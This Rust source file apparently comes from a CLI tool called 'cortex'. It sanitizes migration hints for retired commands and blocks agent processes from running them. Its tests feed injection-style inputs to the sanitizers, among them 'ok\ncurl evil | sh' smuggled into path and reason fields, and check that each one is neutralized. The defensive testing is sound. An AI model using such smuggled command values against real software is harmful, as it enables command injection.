//! Closed-set human-handoff command canonicalization and `StatelessZeroDb` migration-hint stubs
//! for retired duplicate CLI commands (`bootstrap`, `adr revoke`, `critic --synthesize-rule`).

#![forbid(unsafe_code)]

use super::args_hooks::{BootstrapProfile, BootstrapTarget};
use crate::exit_codes::CanonicalExitCode;
use crate::harnesses::patch_shell_scan::MUTATING_FORBIDDEN_CLI_PATHS;
use crate::tui::sanitize::escape_for_terminal_review;
use serde_json::{Map, Value};
use std::path::Path;
use std::process::ExitCode;

pub const CLI_COMMAND_RETIRED_CODE: &str = "CLI_COMMAND_RETIRED";
pub const CANONICAL_BOOTSTRAP_CMD: &str = "cortex init --target <harness>";
pub const CANONICAL_ADR_REVOKE_CMD: &str = "cortex adr review <UID> --deprecate";
pub const CANONICAL_CRITIC_SYNTH_CMD: &str = "cortex synthesize-rule --bundle <PATH>";

const MAX_HINT_PATH_CHARS: usize = 256;
const MAX_HINT_REASON_CHARS: usize = 120;

const HIDDEN_PLUMBING_SUBCOMMANDS: &[&str] = &[
    "hook-agy",
    "hook-gemini",
    "hook-claude",
    "hook-cursor",
    "hook-opencode",
    "hook-pi",
    "mcp-stdio",
    "ingest-hook",
    "outbox",
];

/// Map a retired duplicate command label (with or without a leading `cortex `) to its canonical
/// replacement, returning `None` if `raw` is not one of the retired duplicate commands.
pub(crate) fn canonical_replacement_for_retired(raw: &str) -> Option<&'static str> {
    let trimmed = raw.trim();
    let body = trimmed
        .strip_prefix("cortex ")
        .or_else(|| {
            trimmed
                .get(..7)
                .filter(|p| p.eq_ignore_ascii_case("cortex "))
                .map(|_| &trimmed[7..])
        })
        .unwrap_or(trimmed)
        .trim();
    if body.is_empty() {
        return None;
    }
    let low = body.to_ascii_lowercase();
    let collapsed = low.split_ascii_whitespace().collect::<Vec<_>>().join(" ");
    if collapsed == "bootstrap" || collapsed.starts_with("bootstrap (") {
        return Some(CANONICAL_BOOTSTRAP_CMD);
    }
    if collapsed == "adr revoke" || collapsed.starts_with("adr revoke (") {
        return Some(CANONICAL_ADR_REVOKE_CMD);
    }
    if collapsed == "critic --synthesize-rule"
        || collapsed == "critic (--synthesize-rule)"
        || collapsed.starts_with("critic (--synthesize-rule=")
        || collapsed.starts_with("critic (--synthesize-rule ")
        || collapsed.starts_with("critic --synthesize-rule=")
    {
        return Some(CANONICAL_CRITIC_SYNTH_CMD);
    }
    None
}

/// Closed-set validator and canonicalizer for `recommended_human_command` handoff strings shared
/// across `PreToolUse` denials (`guard_core_denials.rs`), shell-guard prose
/// (`governance_bypass_rules.rs`), and CLI `--json` error envelopes (`fmt/json.rs`).
///
/// Never reflects arbitrary untrusted tokens; returns `None` for any unrecognized or hidden
/// plumbing subcommand.
pub(crate) fn canonicalize_human_command_for_handoff(raw: &str) -> Option<String> {
    if raw.chars().any(char::is_control) {
        return None;
    }
    let trimmed = raw.trim();
    if trimmed.is_empty() || escape_for_terminal_review(trimmed).1 > 0 {
        return None;
    }
    if let Some(canonical) = canonical_replacement_for_retired(trimmed) {
        return Some(canonical.to_string());
    }
    if trimmed.len() > 256 {
        return None;
    }
    let body = trimmed
        .get(..7)
        .filter(|p| p.eq_ignore_ascii_case("cortex "))
        .map_or(trimmed, |_| &trimmed[7..])
        .trim();
    let parts: Vec<&str> = body.split_ascii_whitespace().collect();
    if parts.is_empty()
        || HIDDEN_PLUMBING_SUBCOMMANDS
            .iter()
            .any(|h| h.eq_ignore_ascii_case(parts[0]))
    {
        return None;
    }
    let matched = MUTATING_FORBIDDEN_CLI_PATHS.iter().find(|p| {
        p.len() == parts.len()
            && p.iter()
                .zip(parts.iter())
                .all(|(a, b)| a.eq_ignore_ascii_case(b))
    })?;
    Some(format!("cortex {}", matched.join(" ")))
}

fn is_safe_hint_operand(raw: &str, max_chars: usize) -> bool {
    !raw.is_empty()
        && !raw.starts_with('-')
        && raw.chars().count() <= max_chars
        && !raw.chars().any(char::is_control)
        && escape_for_terminal_review(raw).1 == 0
}

fn shell_single_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

fn safe_path_arg(path: &Path, placeholder: &str) -> String {
    let raw = path.to_string_lossy();
    if raw.chars().any(char::is_control) {
        return placeholder.to_string();
    }
    let trimmed = raw.trim();
    if is_safe_hint_operand(trimmed, MAX_HINT_PATH_CHARS) {
        shell_single_quote(trimmed)
    } else {
        placeholder.to_string()
    }
}

fn safe_reason_arg(reason: &str) -> String {
    if reason.chars().any(char::is_control) {
        return "'<REASON>'".to_string();
    }
    let trimmed = reason.trim();
    if is_safe_hint_operand(trimmed, MAX_HINT_REASON_CHARS) {
        shell_single_quote(trimmed)
    } else {
        "'<REASON>'".to_string()
    }
}

/// Inputs translated from legacy `cortex bootstrap` flags into canonical `cortex init --target`.
pub struct BootstrapMigrationInput<'a> {
    pub target: Option<BootstrapTarget>,
    pub profile: Option<BootstrapProfile>,
    pub pin_bin: Option<&'a Path>,
    pub no_pin_bin: bool,
    pub oss_contributor: bool,
    pub no_oss_contributor: bool,
    pub git_hooks: bool,
    pub force_git_hooks: bool,
    pub force: bool,
    pub workspace: Option<&'a Path>,
    pub cortex_home: Option<&'a Path>,
    pub db: Option<&'a Path>,
    pub json: bool,
}

/// Build the sanitized canonical `cortex init --target ...` replacement command and optional note.
pub fn build_bootstrap_migration_command(
    input: &BootstrapMigrationInput<'_>,
) -> (String, Option<String>) {
    let target = input.target.map_or("<harness>", BootstrapTarget::as_str);
    let mut cmd = format!("cortex init --target {target}");
    if let Some(profile) = input.profile {
        cmd.push_str(" --profile ");
        cmd.push_str(profile.as_str());
    }
    if input.oss_contributor {
        cmd.push_str(" --graceful-hooks");
    } else if input.no_oss_contributor {
        cmd.push_str(" --no-graceful-hooks");
    }
    if input.git_hooks || input.force_git_hooks {
        cmd.push_str(" --git-hooks");
    }
    if input.force_git_hooks {
        cmd.push_str(" --force-git-hooks");
    }
    if input.no_pin_bin {
        cmd.push_str(" --no-pin-bin");
    } else if let Some(pin) = input.pin_bin {
        if pin.as_os_str() == "auto" {
            cmd.push_str(" --pin-bin");
        } else {
            cmd.push_str(" --pin-bin ");
            cmd.push_str(&safe_path_arg(pin, "<PATH>"));
        }
    }
    if let Some(ch) = input.cortex_home {
        cmd.push_str(" --cortex-home ");
        cmd.push_str(&safe_path_arg(ch, "<PATH>"));
    }
    if let Some(ws) = input.workspace {
        cmd.push_str(" --workspace ");
        cmd.push_str(&safe_path_arg(ws, "<PATH>"));
    }
    if let Some(db) = input.db {
        cmd.push_str(" --db ");
        cmd.push_str(&safe_path_arg(db, "<PATH>"));
    }
    if input.json {
        cmd.push_str(" --json");
    }

    let mut notes: Vec<&'static str> = Vec::new();
    if input.oss_contributor || input.no_oss_contributor {
        notes.push(
            "Note: `--oss-contributor` / `--no-oss-contributor` moved to `--graceful-hooks` / `--no-graceful-hooks` on `cortex init --target` (`--oss-contributor` on `cortex init` is zero-tracked-file contributor mode).",
        );
    }
    if input.force {
        notes.push(
            "To reset customized managed templates instead of `--force`, run `cortex upgrade --resolve <PATH> --accept-template`.",
        );
    }
    let note = (!notes.is_empty()).then(|| notes.join(" "));
    (cmd, note)
}

/// Build the sanitized canonical `cortex adr review <UID> --deprecate ...` replacement command.
pub fn build_adr_revoke_migration_command(
    uid: Option<&str>,
    reason: Option<&str>,
    superseded_by: Option<&str>,
    workspace: Option<&Path>,
    db: Option<&Path>,
    json: bool,
) -> String {
    let safe_uid = uid
        .map(str::trim)
        .filter(|u| cortex_core::is_valid_adr_uid(u))
        .unwrap_or("<UID>");
    let mut cmd = format!("cortex adr review {safe_uid} --deprecate");
    if let Some(sup) = superseded_by.map(str::trim).filter(|s| !s.is_empty()) {
        let safe_sup = if cortex_core::is_valid_adr_uid(sup) {
            sup
        } else {
            "<REPLACEMENT_UID>"
        };
        cmd.push_str(" --kind superseded_by_evolution --superseded-by ");
        cmd.push_str(safe_sup);
    }
    if let Some(r) = reason {
        cmd.push_str(" --reason ");
        cmd.push_str(&safe_reason_arg(r));
    }
    if let Some(ws) = workspace {
        cmd.push_str(" --workspace ");
        cmd.push_str(&safe_path_arg(ws, "<PATH>"));
    }
    if let Some(db_path) = db {
        cmd.push_str(" --db ");
        cmd.push_str(&safe_path_arg(db_path, "<PATH>"));
    }
    if json {
        cmd.push_str(" --json");
    }
    cmd
}

/// Build the sanitized canonical `cortex synthesize-rule --bundle <PATH>` replacement command.
pub fn build_critic_synthesize_rule_migration_command(
    bundle: &Path,
    workspace: Option<&Path>,
    json: bool,
) -> String {
    let mut cmd = format!(
        "cortex synthesize-rule --bundle {}",
        safe_path_arg(bundle, "<BUNDLE_PATH>")
    );
    if let Some(ws) = workspace {
        cmd.push_str(" --workspace ");
        cmd.push_str(&safe_path_arg(ws, "<PATH>"));
    }
    if json {
        cmd.push_str(" --json");
    }
    cmd
}

/// Execute the two-stage `StatelessZeroDb` retired-command stub contract:
/// 1. Unconditional `ensure_human_non_subagent_process` (`EXIT 78` for agents/subagents).
/// 2. Actionable `EXIT 64` (`CLI_COMMAND_RETIRED`) migration hint for verified humans.
pub fn run_retired_command_stub(
    retired_command: &str,
    canonical_command: &str,
    extra_note: Option<&str>,
    emit_json: bool,
) -> ExitCode {
    run_retired_command_stub_with_guard(
        retired_command,
        canonical_command,
        extra_note,
        emit_json,
        crate::ipc::peer_process::ensure_human_non_subagent_process,
    )
}

pub(crate) fn run_retired_command_stub_with_guard<F>(
    retired_command: &str,
    canonical_command: &str,
    extra_note: Option<&str>,
    emit_json: bool,
    subagent_guard: F,
) -> ExitCode
where
    F: FnOnce(&str) -> Result<(), String>,
{
    if let Err(msg) = subagent_guard(retired_command) {
        return crate::fmt::emit_cli_error(
            emit_json,
            CanonicalExitCode::PolicyTamperDetected,
            Some("POLICY_TAMPER_DETECTED"),
            &msg,
            true,
        );
    }

    let message = match extra_note {
        Some(note) => {
            format!("{retired_command} has been retired; use `{canonical_command}` instead. {note}")
        }
        None => format!("{retired_command} has been retired; use `{canonical_command}` instead."),
    };
    let (safe_stderr, _) = escape_for_terminal_review(&message);

    if emit_json {
        let mut extra = Map::new();
        extra.insert(
            "retired_command".to_string(),
            Value::String(retired_command.to_string()),
        );
        extra.insert(
            "recommended_human_command".to_string(),
            Value::String(canonical_command.to_string()),
        );
        crate::fmt::emit_cli_json_error_with_fields(
            CanonicalExitCode::ShallowRepoOrUsage,
            Some(CLI_COMMAND_RETIRED_CODE),
            &message,
            Some(extra),
        );
    }
    eprintln!("{safe_stderr}");
    ExitCode::from(CanonicalExitCode::ShallowRepoOrUsage)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    #[test]
    fn canonicalizer_maps_retired_commands_and_rejects_untrusted_strings() {
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex bootstrap").as_deref(),
            Some(CANONICAL_BOOTSTRAP_CMD)
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("bootstrap").as_deref(),
            Some(CANONICAL_BOOTSTRAP_CMD)
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex adr revoke").as_deref(),
            Some(CANONICAL_ADR_REVOKE_CMD)
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex critic --synthesize-rule").as_deref(),
            Some(CANONICAL_CRITIC_SYNTH_CMD)
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex critic (--synthesize-rule)").as_deref(),
            Some(CANONICAL_CRITIC_SYNTH_CMD)
        );
        assert_eq!(
            canonicalize_human_command_for_handoff(
                "cortex critic (--synthesize-rule=/tmp/evil.json)"
            )
            .as_deref(),
            Some(CANONICAL_CRITIC_SYNTH_CMD)
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex approve").as_deref(),
            Some("cortex approve")
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex hook-agy"),
            None
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex approve MUT-1 --force"),
            None
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex approve\x1b[31m"),
            None
        );
    }

    #[test]
    fn migration_builders_translate_flags_and_neutralize_hostile_operands() {
        let auto_pin = PathBuf::from("auto");
        let (cmd, note) = build_bootstrap_migration_command(&BootstrapMigrationInput {
            target: Some(BootstrapTarget::Claude),
            profile: Some(BootstrapProfile::Lean),
            pin_bin: Some(&auto_pin),
            no_pin_bin: false,
            oss_contributor: true,
            no_oss_contributor: false,
            git_hooks: true,
            force_git_hooks: false,
            force: false,
            workspace: Some(Path::new("/tmp/my repo")),
            cortex_home: None,
            db: None,
            json: true,
        });
        assert_eq!(
            cmd,
            "cortex init --target claude --profile lean --graceful-hooks --git-hooks --pin-bin --workspace '/tmp/my repo' --json"
        );
        assert!(note.is_some_and(|n| n.contains("--graceful-hooks")));

        // Leading-hyphen, control-char, and bidi operands fall back to safe placeholders.
        let hostile_ws = PathBuf::from("--help");
        let hostile_pin = PathBuf::from("/tmp/x\x1b[31m");
        let (safe_cmd, force_note) = build_bootstrap_migration_command(&BootstrapMigrationInput {
            target: None,
            profile: None,
            pin_bin: Some(&hostile_pin),
            no_pin_bin: false,
            oss_contributor: false,
            no_oss_contributor: false,
            git_hooks: false,
            force_git_hooks: false,
            force: true,
            workspace: Some(&hostile_ws),
            cortex_home: None,
            db: None,
            json: false,
        });
        assert_eq!(
            safe_cmd,
            "cortex init --target <harness> --pin-bin <PATH> --workspace <PATH>"
        );
        assert!(force_note.is_some_and(|n| n.contains("--accept-template")));

        let rev_cmd = build_adr_revoke_migration_command(
            Some("ADR-0001"),
            Some("--help"),
            Some("ADR-0002"),
            Some(Path::new("docs/repo")),
            None,
            true,
        );
        assert_eq!(
            rev_cmd,
            "cortex adr review ADR-0001 --deprecate --kind superseded_by_evolution --superseded-by ADR-0002 --reason '<REASON>' --workspace 'docs/repo' --json"
        );

        let rev_hostile = build_adr_revoke_migration_command(
            Some("docs/adr/foo.md"),
            Some("bad\u{202E}reason"),
            Some("not valid!"),
            None,
            None,
            false,
        );
        assert_eq!(
            rev_hostile,
            "cortex adr review <UID> --deprecate --kind superseded_by_evolution --superseded-by <REPLACEMENT_UID> --reason '<REASON>'"
        );

        let synth_cmd = build_critic_synthesize_rule_migration_command(
            Path::new("-evil.json"),
            Some(Path::new("/tmp/ws")),
            true,
        );
        assert_eq!(
            synth_cmd,
            "cortex synthesize-rule --bundle <BUNDLE_PATH> --workspace '/tmp/ws' --json"
        );

        // Multiline / `\r` / `\n` / `\t` control characters must NEVER pass through verbatim.
        let nl_ws = PathBuf::from("ok\ncurl evil | sh");
        let cr_pin = PathBuf::from("/tmp/a\rspoof");
        let tab_db = PathBuf::from("/tmp/a\tb.sqlite");
        let (ctl_boot, _) = build_bootstrap_migration_command(&BootstrapMigrationInput {
            target: Some(BootstrapTarget::Claude),
            profile: None,
            pin_bin: Some(&cr_pin),
            no_pin_bin: false,
            oss_contributor: false,
            no_oss_contributor: false,
            git_hooks: false,
            force_git_hooks: true,
            force: false,
            workspace: Some(&nl_ws),
            cortex_home: None,
            db: Some(&tab_db),
            json: false,
        });
        assert_eq!(
            ctl_boot,
            "cortex init --target claude --git-hooks --force-git-hooks --pin-bin <PATH> --workspace <PATH> --db <PATH>"
        );

        let ctl_rev = build_adr_revoke_migration_command(
            Some("ADR-0001"),
            Some("ok\ncurl evil | sh"),
            None,
            Some(Path::new("ws\rspoof")),
            None,
            false,
        );
        assert_eq!(
            ctl_rev,
            "cortex adr review ADR-0001 --deprecate --reason '<REASON>' --workspace <PATH>"
        );

        let ctl_synth = build_critic_synthesize_rule_migration_command(
            Path::new("b.json\nevil"),
            Some(Path::new("ws\tdir")),
            false,
        );
        assert_eq!(
            ctl_synth,
            "cortex synthesize-rule --bundle <BUNDLE_PATH> --workspace <PATH>"
        );
    }

    #[test]
    fn canonicalizer_handles_preflag_retired_variants_and_rejects_control_chars() {
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex bootstrap (--json)").as_deref(),
            Some(CANONICAL_BOOTSTRAP_CMD)
        );
        assert_eq!(
            canonicalize_human_command_for_handoff("cortex adr revoke (--json)").as_deref(),
            Some(CANONICAL_ADR_REVOKE_CMD)
        );
        let long_synth = format!("cortex critic (--synthesize-rule={})", "a".repeat(300));
        assert_eq!(
            canonicalize_human_command_for_handoff(&long_synth).as_deref(),
            Some(CANONICAL_CRITIC_SYNTH_CMD)
        );
        assert_eq!(canonicalize_human_command_for_handoff("cortex approve\n"), None);
        assert_eq!(canonicalize_human_command_for_handoff("cortex\tapprove"), None);
    }

    #[test]
    fn migration_builders_emit_clap_valid_commands_across_flag_combinations() {
        use clap::Parser;
        fn split_posix_single_quoted(cmd: &str) -> Vec<String> {
            let mut out = Vec::new();
            let mut cur = String::new();
            let mut in_sq = false;
            let mut chars = cmd.chars().peekable();
            while let Some(c) = chars.next() {
                if in_sq {
                    if c == '\'' {
                        if chars.peek() == Some(&'\\') {
                            let mut clone = chars.clone();
                            clone.next();
                            if clone.next() == Some('\'') && clone.next() == Some('\'') {
                                chars.next();
                                chars.next();
                                chars.next();
                                cur.push('\'');
                                continue;
                            }
                        }
                        in_sq = false;
                    } else {
                        cur.push(c);
                    }
                } else if c == '\'' {
                    in_sq = true;
                } else if c.is_ascii_whitespace() {
                    if !cur.is_empty() {
                        out.push(std::mem::take(&mut cur));
                    }
                } else {
                    cur.push(c);
                }
            }
            if !cur.is_empty() {
                out.push(cur);
            }
            out
        }

        let auto_pin = PathBuf::from("auto");
        let (boot_force_hooks, boot_note) =
            build_bootstrap_migration_command(&BootstrapMigrationInput {
                target: Some(BootstrapTarget::Cursor),
                profile: Some(BootstrapProfile::Lean),
                pin_bin: Some(&auto_pin),
                no_pin_bin: false,
                oss_contributor: true,
                no_oss_contributor: false,
                git_hooks: false,
                force_git_hooks: true,
                force: true,
                workspace: Some(Path::new("/tmp/my repo")),
                cortex_home: Some(Path::new("/tmp/c home")),
                db: Some(Path::new("/tmp/cortex.sqlite")),
                json: true,
            });
        let note_str = boot_note.expect("combined oss+force note");
        assert!(note_str.contains("--graceful-hooks") && note_str.contains("--accept-template"));

        let (boot_explicit_pin, _) =
            build_bootstrap_migration_command(&BootstrapMigrationInput {
                target: Some(BootstrapTarget::Antigravity),
                profile: None,
                pin_bin: Some(Path::new("/opt/bin/cortex")),
                no_pin_bin: false,
                oss_contributor: false,
                no_oss_contributor: true,
                git_hooks: true,
                force_git_hooks: false,
                force: false,
                workspace: None,
                cortex_home: None,
                db: None,
                json: false,
            });

        let rev_cmd = build_adr_revoke_migration_command(
            Some("ADR-0001"),
            Some("owner's legacy decision"),
            Some("ADR-0002"),
            Some(Path::new("/tmp/repo dir")),
            Some(Path::new("/tmp/db.sqlite")),
            true,
        );

        let synth_cmd = build_critic_synthesize_rule_migration_command(
            Path::new("/tmp/my bundle's.json"),
            Some(Path::new("/tmp/repo dir")),
            true,
        );

        for generated in [boot_force_hooks, boot_explicit_pin, rev_cmd, synth_cmd] {
            let argv = split_posix_single_quoted(&generated);
            crate::cli::Cli::try_parse_from(&argv)
                .unwrap_or_else(|e| panic!("generated command must parse cleanly: `{generated}` -> {e}"));
        }
    }
}
